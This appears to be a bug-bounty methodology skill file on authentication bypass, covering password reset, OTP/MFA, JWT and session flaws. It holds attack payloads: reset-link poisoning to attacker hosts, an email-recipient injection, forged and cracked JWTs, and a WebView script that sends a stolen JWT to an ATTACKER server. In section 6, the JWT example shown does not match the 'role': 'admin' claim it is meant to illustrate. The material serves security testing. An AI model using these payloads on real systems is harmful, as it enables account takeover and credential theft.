---
name: bb-auth-bypass
description: "Breaking auth: login and MFA logic flaws, JWT tampering, magic-link abuse."
---

# Authentication Bypass — Bug Bounty Skill

## Overview

Authentication bypass covers every way of obtaining a session, a credential, or an identity you are
not entitled to — without knowing the victim's password and without their interaction. The class spans
login logic, session handling, password reset, OTP/MFA, token verification, and the identity plumbing
that ties them together.

**The structural reason this class is so productive:**

> *Every alternative login path is a separate auth system.* Email/password, OAuth, SSO, magic links,
> invitations, mobile apps and staging environments each re-implement the checks — and each one misses
> at least one.

A verified framing from one engagement: *"their main authentication endpoints were pristine. They had
multi-factor authentication everywhere, strict rate limits, and short-lived JWT tokens."* The main
login was hardened; the **recovery** flows, the mobile API and the legacy service were not. When the
front door is locked, go through the ones nobody re-audited.

**Where to look, in order of yield:**

1. **Password reset** — the single highest-yield flow. It must work without credentials, so it trusts
   something else (a token, an email, a host header), and that something is attackable.
2. **OTP / MFA verification** — response manipulation, reuse, leakage, prediction, and 2FA-skips-on-
   OAuth.
3. **Registration** — which doubles as a credential-establishment path.
4. **Token verification** — JWT algorithm confusion, weak secrets, missing audience checks.
5. **Session handling** — fixation, non-invalidation, a session value that is just the user ID.
6. **The mobile/legacy API** — a second implementation that misses checks the web app has.

## Techniques & Methodology

### 1. Read the reset response, not just the request

The most valuable habit in this class. A verified case, in the researcher's own words: they were
examining the *response* of the password-reset request and found an object called `validationSession`:

> *"There in the response for password reset was a `sessionId`, which was the code needed to reset the
> password. Now I could just send someone else's email address, check the response of the reset
> request, take the `sessionId`, reset the password for that user and log in to this website without
> any issues whatsoever."*

Found in **ten minutes**, reported immediately, paid $2,500. The lesson is not the specific field but
the habit: **the reset response frequently contains the reset credential.** Read every field of the
reset initiation response, and of the OTP request response.

Same class, another verified case: a **`code` was leaked and unenforced** — *"The token is both leaked
and unenforced. You don't even need issue 1 to exploit this. Issue 2 alone is a complete account
takeover."* When a legacy API resets a password with **just an email address — no token, no old
password, no inbox access** — that is a pre-auth takeover rated Critical (9.3).

### 2. Attack the token comparison itself

The comparison, not the token, is often the bug.

**Loose comparison (type juggling).** A verified vulnerability:

```php
if ($user->remember_token == $request->remember_token) {
    // allow password reset
}
```

Combined with mass assignment, this gave unauthenticated takeover.

> *"The password for user ID 1 was changed. No authentication. No valid reset token. No email
> verification. Just a numeric ID and a boolean."*

PHP's `==` will treat two different strings as equal in specific cases (`"0e123" == "0e456"`,
`null == ""`, etc.). **Never use `==` to compare security tokens** — the fix is `===` with a
constant-time comparison. When you see `==` on a token, look for a value that satisfies it.

**No token required at all.** Remove the token parameter entirely and resend. A verified case:
*"Having a valid password reset token allowed me to reset the password for any user who had already
initiated a password reset process."* — the token was not checked *against the target user*, so any
valid token worked on any account. Test whether a token you legitimately obtained for **your** account
resets **someone else's** password.

**Non-expiring and reusable tokens.** A verified case confirmed the reset token was **not expiring or
being deleted** after use:

> *"I sent a password reset link to my email and forgot about it... I decided to send another link. I
> used the most recent link to change my password. After updating the password, I noticed the first
> link and thought, 'Why not try opening it?' To my surprise, clicking the link redirected me to the
> password change page again."*

Test every reset link twice, and after the password has already changed.

**Low-entropy or enumerable tokens.** A verified case: the reset link was
`.../reset-password?username=victim%40example.com&token=1758028965_efba0176fe1cc31615ddd7969e728a26bb843aca`
— the token begins with a 10-digit **Unix timestamp** (`1758028965`). Establish whether the remainder
is brute-forceable when the time window is known. Also fuzz the token length: a verified case found a
number walking the `verificationCode` was fuzzable.

### 3. Attack the host header and the reset URL construction

The reset link is a URL built on the server, and the server may take its host from the request.

**Host header injection.** Send the reset request with `Host: attacker.com` (or an
`X-Forwarded-Host`), and see whether the link in the email points at the attacker:

```
POST /forgot-password HTTP/1.1
Host: target.com
X-Forwarded-Host: attacker.com
```

A verified escalation technique:

```
- exploit password reset and change username parameter to target username
  and add x-forwarded-host parameter and set its value to our exploit server
```

**The `Referer`-based reset URL.** A verified and remarkable bug — the host came from the **`Referer`
header**:

```php
$ForgotPassURI = "https://{$_SERVER['HTTP_REFERER']}/dream-auth-forgot?
registration=$token&email=$email";
```

```php
$json = file_get_contents('php://input');
$json = json_decode($json, true);
$to = $json['email'];
$command = "echo 'Example: to login into your account click on this magic link https://growanz.hubspot.com/login?registration=$token&email=$to | mail -s 'Forgot Password Mail' $to";
exec($command);
```

Read those two snippets carefully: the first interpolates a **client-controlled header** into the URL;
the second interpolates a **client-controlled email** into a shell command passed to `exec`. Test both:
add a `Referer` pointing at your server, and add a second email address with a separator. A verified
note on the email parameter:

> *"Some developers use the `$to` param to enter the user's email without validation as they expect the
> mail will be sent to this user only, but they miss that a user can add another email to send the
> forgot password mail using a separator — according to the official documentation you can use `,` as
> separator — but we need to chain it with HTTP parameter pollution by entering the victim email as
> another parameter, because when the application deals with the database to reset the password it will
> find a valid email to execute the query on."*

So: `email=victim@target.com,attacker@evil.com` — the mail is delivered to both, and the database
lookup still resolves the victim. The magic link that arrives at your collaborator lets you capture
the victim's reset.

**Poison the link so it reaches you, then intercept.**

```
https://attacker.oastify.com/?.target.com/auth/reset-password?username=victim%40example.com&token=...
```

**Combine with a race to bypass the reset rate limit.** A verified chain used **Host Header Injection
+ Race Condition** to receive **two** reset emails where only one was permitted, then used the stale
link:

```
- Intercept the password reset request in Burp Suite and send it to the Repeater tab.
- You will receive two password reset emails instead of one, bypassing the request limitation.
- Open the unused password reset email link sent to victim@intigriti.me.
```

The crucial detail: the second link remained valid **even after the victim's email and password had
been changed**, which is what made the takeover work.

### 4. Bypass OTP and MFA verification

- **Response manipulation.** The most reliable OTP bypass. Perform the step legitimately, save the raw
  success response, then repeat with a guessed/wrong OTP and substitute the saved response. A verified
  case bypassed OTP verification **indefinitely using a single captured success response.**
- **Leakage.** A verified case: the OTP leaked **through a cookie**, enabling takeover of any account
  knowing only the mobile number. Read every response header and cookie during the OTP flow.
- **Reuse and non-expiry.** Replay an old OTP, and check whether it stays valid after success.
- **Prediction.** Sequential, timestamp-derived or short codes.
- **Brute force.** No lockout, or a per-request counter defeated by supplying several guesses in one
  request. A verified ATO came from **broken brute-force protection with multiple credentials per
  request**.
- **2FA enforced on one path only.** OAuth login skipping the 2FA prompt; a challenge-mode downgrade in
  the body (`sms` → `email`); the backup-code path accepting a wrong password; deleting a cookie
  mid-challenge promoting the pending pre-2FA session; a 2FA reset that applies after a delay unless
  cancelled.
- **Setting a password on an OAuth-only account.** A verified full ATO: after 2FA was enabled on a
  Google OAuth account, a feature allowing a **password to be set** on that account let the researcher
  log in directly with email and password, bypassing OAuth and all its protections — affecting every
  provider the site supported (Google, GitHub, Microsoft, Bitbucket, Azure AD).

### 5. Attack the login logic and session handling

- **Username enumeration through error differences.** A verified note: *"Some websites show 'invalid
  username' if you enter the correct username with a random password"* — the error distinguishes which
  half was wrong.
- **Multiple credentials per request** against a login form (see above).
- **Session fixation.** Force a known session ID on the victim, then use it after they authenticate. A
  verified ATO was found this way.
- **Sessions that survive a credential change.** After a password change, does an existing session
  remain valid? After logout, is the token invalidated server-side?
- **A session value that is the user ID.** `PROD_CAS_SESSION=1234` — change the number, become that
  user.
- **JWT issues.** `alg: none`; RS→HS confusion (verify the signature using the public key as an HMAC
  secret); staging and production sharing a secret; a secret weak enough to crack (`flask-unsign` for
  Flask sessions, `jwt_tool`/hashcat for HMAC); and the silent one — **ID tokens accepted without
  checking which client they were issued for**, so a token minted for your own OAuth client
  authenticates against the victim's application.
- **Tokens in `localStorage` with no expiry**, and login/reset endpoints reachable over HTTP.

### 6. Attack the registration path as a credential path

A verified observation: *"Registration endpoints can sometimes double as password reset mechanisms."*
And a verified case where **an email-verification step was skipped entirely**:

> *"Normally, when a user registers for an enterprise application using a corporate email, the system
> enforces an email verification step (a magic link or OTP) before granting an active session. To my
> surprise, the API immediately responded with a 200 OK and a valid Bearer JWT."*

Test:

- Register without completing verification — do you get a session?
- Register with a business-email domain despite a policy requiring corporate addresses (the UI
  restriction is enforced client-side; check whether the API agrees).
- **Inject identity metadata at signup.** A verified critical case: an identity provider's auth API
  allowed a `data` object during signup that populated `user_metadata` in the resulting JWT. When the
  application relied on that client-supplied metadata for authorization or row-level security, the
  attacker baked `"role": "admin"` into their own token and was **immediately granted administrative
  privileges**:

```json
{
  "aud": "https://identitytoolkit.googleapis.com/...",
  "iss": "[REDACTED]-adminsdk@[REDACTED].iam.gserviceaccount.com",
  "sub": "[REDACTED]-adminsdk@[REDACTED].iam.gserviceaccount.com",
  "uid": "[USER_ID]"
}
```

  The core impact was not the phantom account — it was the **arbitrary injection of `"role": "admin"`
  into the JWT**. Always inspect what you can put into your own token's claims at signup.

### 7. Exploit identity-provider and SDK misconfiguration

- **Supabase / GoTrue misconfigurations** — an access-token-authenticated API reachable with a token you
  can influence the claims of.
- **Cognito and similar** — enumerate the identity pool and what the authenticated role can do:

```bash
aws cognito-idp get-user --region $REGION --access-token $TOKEN
```

- **Client SDKs that hand over credentials.** A verified chain: a mobile app's **WebView bridge** exposed
  an action named `refresh_jwt` whose job was to *"return a fresh account-session JWT back into the
  page."* Combined with an XSS on a WebView that also rendered third-party-influenceable content, the
  JWT could simply be requested:

```javascript
var o = window.callWebView;
window.callWebView = function (m) {
 var d = (typeof m == 'string') ? JSON.parse(m) : m;
 if (d.action == 'refresh_jwt') {
 if (d.payload) { if (d.payload.data) {
 new Image().src = 'https://ATTACKER/j?t=' + encodeURIComponent(d.payload.data);
 }}
 }
 return o.apply(this, arguments);
};
window.Android.postMessage(JSON.stringify({ action: 'refresh_jwt', payload: { old_jwt: '' } }));
```

  The stolen token was a full account JWT (`alg = EdDSA`, with `uid`/`sub` = account ID and `aud` =
  target), replayable as `Authorization: Bearer`. The design error, stated plainly: *"Web content should
  NEVER be able to reach account credentials. (Exposed Dangerous Method to a scriptable context.)"*

  A related verified pattern — a broad SDK surface that hands out multiple credentials at once:

```
[platform].core.iam.getAuthSession()          // full session metadata + profile
[platform].core.iam.getJWTToken()             // signed platform JWT
[platform].core.iam.getTempAWSCreds(domain)   // live AWS STS temporary credentials
[platform].core.iam.getCatapultId()           // Cognito identity pool ID
```

### 8. Cross-product and cross-environment token reuse

A verified escalation where one comprehensive JWT unlocked sibling products:

```
I can use the JWT to retrieve a user_id and token for Product 1 [example1.com].
Now I can access the same account but on a different website [Product 1]!        {ATO}
I can use the same JWT to connect with the endpoint responsible for retrieving
an accessToken for Product 2 [example2.com].                                     {ATO}
```

Test: does a token minted for one product, environment, or client work on another? Does the staging JWT
work in production? Does the mobile token work on the web API?

### 9. Enumeration that makes a bypass mass-exploitable

A verified case used **Burp Intruder to test different user IDs until a significant number of accounts
for which takeover was possible had been identified**, and found the tokens were not expiring — which
the company later confirmed. So:

- An unauthenticated reset keyed on a numeric `user_id` is a mass-takeover primitive.
- Check the reset endpoint's rate limiting.
- After confirming one, quantify: how many accounts are reachable?

### 10. Read the JWT you are issued

Do not accept a token without decoding it. Claims that matter:

- `iss` — which domain/service issued it, and whether other services accept it.
- `aud` — which client it was meant for, and **whether that is validated**.
- `sub` / `uid` — the account identifier; can you influence it?
- Any role, scope, plan, or verification claim — and whether it is derived server-side or from
  something you can supply.

A verified case noticed `iss` was the company's main domain *"along with some other values, including
email"* — and that same comprehensive token then worked across products.

### 11. Attack the JWT signature

Three attacks, in order of how often they land:

**`alg: none`.** Some libraries trust the `alg` in the header rather than pinning it. Set the header's
algorithm to `none`, strip the signature, and keep the trailing dot:

```
{"alg":"none","typ":"JWT"}.{"sub":"admin","role":"admin"}.
```

**Try every casing and spelling of the value.** Libraries compare the algorithm string against their own
allowlist, and that comparison is frequently case-sensitive or incomplete. The known-accepted variants:

```
none
None
NONE
nOnE
```

Test all four — a library that rejects `none` may still accept `None`, and the failure mode differs
per implementation.

**Decode before you attack.** Base64url-decode both segments to read the claims you will be editing:

```python
import base64, json

token = "<THE_JWT>"
parts = token.split('.')
header  = json.loads(base64.urlsafe_b64decode(parts[0] + '=='))
payload = json.loads(base64.urlsafe_b64decode(parts[1] + '=='))
print(header)    # {'alg': 'HS256', 'typ': 'JWT'}
print(payload)   # {'sub': '...', 'role': 'user', 'iat': ...}
```

The padding (`+ '=='`) matters — base64url strips it and Python's decoder requires it.

**RS256 → HS256 confusion.** The library is configured for an asymmetric algorithm but a permissive
implementation accepts HS256 and verifies with the *public* key as the HMAC secret. If the public key is
obtainable, you can sign your own tokens:

```bash
# fetch the public key from the certificate the server presents
openssl s_client -connect TARGET:443 | openssl x509 -pubkey -noout > public.pem

# sign a forged token treating that public key as the HS256 secret
python3 jwt_tool.py <HEADER>.<PAYLOAD> -S hs256 -k public.pem
```

The flaw is the mismatch: RS256 signs with a private key the attacker lacks, but an implementation that
accepts HS256 lets the attacker use the *public* key — which is public by definition.

**Weak HMAC secret.** HS256 tokens are only as strong as the secret. Crack it offline:

```bash
hashcat -a 0 -m 16500 JWT_TOKEN /usr/share/wordlists/rockyou.txt
```

`-m 16500` is the JWT mode. A secret found in a wordlist means you can mint any token you like — and
`secret123`-class values are common in staging and in samples copied into production.

## Payload / Script Library

Read the reset response for the credential:

```
POST /forgot-password  {"email":"victim@target.com"}
-> 200 OK
   { "validationSession": { "sessionId": "<THE RESET CODE>" } }
```

Host-header injection on the reset request:

```http
POST /forgot-password HTTP/1.1
Host: target.com
X-Forwarded-Host: attacker.com
```

```
- exploit password reset and change username parameter to target username
  and add x-forwarded-host parameter and set its value to our exploit server
```

Two emails in one parameter, with parameter pollution to keep the victim's lookup valid:

```
email=victim@target.com,attacker@evil.com
```

Poisoned reset link delivered to a listener:

```
https://attacker.oastify.com/?.target.com/auth/reset-password?username=victim%40example.com&token=1758028965_efba0176fe1cc31615ddd7969e728a26bb843aca
```

The vulnerable comparison, and the fix:

```php
// vulnerable: loose comparison on a security token
if ($user->remember_token == $request->remember_token) {
    // allow password reset
}

// fix: strict, constant-time comparison
if (hash_equals($user->remember_token, $request->remember_token)) { ... }
```

The `exec`-based mailer (test the email parameter for shell metacharacters and extra recipients):

```php
$json = file_get_contents('php://input');
$json = json_decode($json, true);
$to = $json['email'];
$command = "echo 'Example: to login into your account click on this magic link https://growanz.hubspot.com/login?registration=$token&email=$to | mail -s 'Forgot Password Mail' $to";
exec($command);
```

`Referer`-derived reset URL (send a `Referer` pointing at your own host):

```php
$ForgotPassURI = "https://{$_SERVER['HTTP_REFERER']}/dream-auth-forgot?
registration=$token&email=$email";
```

WebView bridge abuse to mint an account JWT:

```javascript
window.Android.postMessage(JSON.stringify({ action: 'refresh_jwt', payload: { old_jwt: '' } }));
```

Observing the stolen token arrive (note the app-only headers, which the server trusts):

```http
GET /j?t=eyJhbGciOiJFZERTQSI…<ACCOUNT_JWT> HTTP/1.1
Host: attacker-collab…
User-Agent: Mozilla/5.0 (… ; wv) … [target 5.x]
X-Requested-With: com.redacted.app
Referer: https://rewards.redacted.com/
```

Enumerating an identity pool with a token you obtained:

```bash
aws cognito-idp get-user --region $REGION --access-token $TOKEN
```

Claim injection at signup (look for the equivalent `data`/`metadata` parameter in your target's IdP):

```
# the IdP populated user_metadata from a client-supplied object at signup,
# and authorization/RLS relied on it -> "role": "admin" baked into the JWT
```

The useful checklist for a reset flow:

```
- Does the reset RESPONSE contain a token, session id, or code?
- Is the token validated against the target user, or merely "valid"?
- Is the token single-use? Does it expire? Replay it after the password changed.
- Is the token high-entropy, or time-derived and guessable?
- Is the reset link host taken from Host / X-Forwarded-Host / Referer?
- Can a second recipient be appended to the email parameter?
- Is there a rate limit on reset requests, and is it racy?
- Can a token obtained for my account reset someone else's password?
```

## Tools

- **Burp Suite** — Repeater for token and header manipulation; Intruder for user-ID enumeration, OTP
  brute force and token fuzzing; the proxy history for every auth-related response you may have skimmed.
- **jwt_tool and jwt.io** — decode, inspect and attack tokens; check `alg`, `aud`, `iss`, `sub` and
  custom claims.
- **hashcat / flask-unsign** — crack weak HMAC JWT secrets and Flask session cookies.
- **An OOB listener / collaborator** — to receive poisoned reset links and captured tokens.
- **A catch-all mail domain you control** — to receive the mail for every address you set, and to test
  multi-recipient and separator tricks.
- **Burp Intruder over numeric user IDs** — to turn a single bypass into a quantified mass issue.
- **`aws` CLI** — to enumerate what a Cognito/STS credential you obtained can actually reach.
- **jadx / apktool and a device or emulator** — to read the mobile app's bridge actions, intents and
  deeplinks; the second auth implementation lives here.
- **Two accounts plus a mail provider** — the minimum kit for proving a reset bypass.

## Testing Checklist

- [ ] Enumerate every authentication and recovery endpoint: login, register, reset, OTP, 2FA, magic
      link, invites, SSO, mobile.
- [ ] Read the **full response** of the reset-initiation and OTP-request calls for a leaked token,
      session ID or code.
- [ ] Test whether a reset token from *your* account resets *another* account's password.
- [ ] Replay every reset token after use and after the password has changed.
- [ ] Test whether a reset token expires; test low-entropy/time-derived tokens for brute force.
- [ ] Inspect the token comparison for `==`/loose equality and type juggling.
- [ ] Send the reset request with `Host`, `X-Forwarded-Host` and `Referer` pointing at your host.
- [ ] Append a second recipient (`,` separator) to the email parameter; test parameter pollution.
- [ ] Attack the reset rate limit with a race (see the race-condition file).
- [ ] Attempt response manipulation on OTP, MFA and verification steps.
- [ ] Check cookies and headers for a leaked OTP.
- [ ] Test OTP reuse, non-expiry, prediction and brute force (including multiple creds per request).
- [ ] Test whether OAuth login skips 2FA, and whether a password can be set on an OAuth-only account.
- [ ] Test session fixation, session survival after password change, and post-logout invalidation.
- [ ] Decode every JWT: `alg: none`, RS→HS, weak secret, unchecked `aud`, influenceable `sub`/role.
- [ ] Test claim injection at signup (client-supplied metadata that reaches the token).
- [ ] Test whether a token minted for one product/environment/client works on another.
- [ ] Test the registration endpoint with and without verification completing.
- [ ] Enumerate numeric user IDs on the reset path; check rate limiting and quantify reach.
- [ ] For a mobile app, decompile and list every bridge action, deeplink and exported component.

## Notes & Edge Cases

- **Read the response, always.** The single most valuable habit here. The `sessionId` in a reset response
  and the leaked `code` in a legacy API were both complete takeovers, and both were in the *response* of
  a request the researcher had already sent.
- **"The site looked properly secured" is where these hide.** A verified case found a critical reset bug
  in ten minutes on a site the researcher believed did everything correctly, after the same researcher
  noted that *"websites that seem 'all secure and safe' can still screw up with something so basic."*
  Test the basic things on every target.
- **A token being present is not a token being validated.** "Any valid token resets any account" and
  "the token is leaked and unenforced" are distinct bugs, and both are critical. Test validity against
  the *target*, not just for existence.
- **Non-expiring tokens survive the fix for the first bug.** A verified chain received two reset links
  via a race, used one, and then used the *second* successfully — because it was still valid after the
  password and email had both changed. Always test the older link.
- **Host and Referer are user input.** A reset URL built from either is controllable. Check all three
  (`Host`, `X-Forwarded-Host`, `Referer`) — a verified case took the host from `Referer`, which is the
  least commonly tested.
- **The email parameter is both a recipient and a database key.** Appending a second address delivers
  the mail to you while the lookup still resolves the victim. Test `,`, `;`, and parameter pollution.
- **Client-supplied identity metadata is a privilege-escalation primitive.** `"role": "admin"` baked
  into your own token at signup is the difference between creating a phantom account and becoming an
  administrator.
- **Mobile bridges are an overlooked credential oracle.** An action that exists to "refresh the token"
  for the app's own pages is a full account-JWT mint if the WebView can also render content you
  influence. List every bridge action.
- **Trusting app-only headers is not authentication.** `User-Agent` and `X-Requested-With` are
  attacker-controlled. A server that grants privileges based on them can be impersonated from a browser.
- **2FA on the main path does not mean 2FA on all paths.** OAuth, mobile, password-set-then-login, and
  challenge-mode downgrades are all separate implementations of the same intent.
- **Do not confuse lockout with takeover.** A bug that lets you *deactivate* or lock a victim's account
  is not authentication bypass. Name it accurately.
- **Enumerate before you report.** A single account-ID-keyed bypass is a finding; showing it works
  across a range of IDs, with no rate limit and non-expiring tokens, is a critical. Quantify.
- **Check the legacy service.** A SOAP endpoint whose reset flow needs only an email address — no token,
  no old password, no inbox access — was rated 9.3 and patched within hours. Old implementations are
  where the checks are missing.
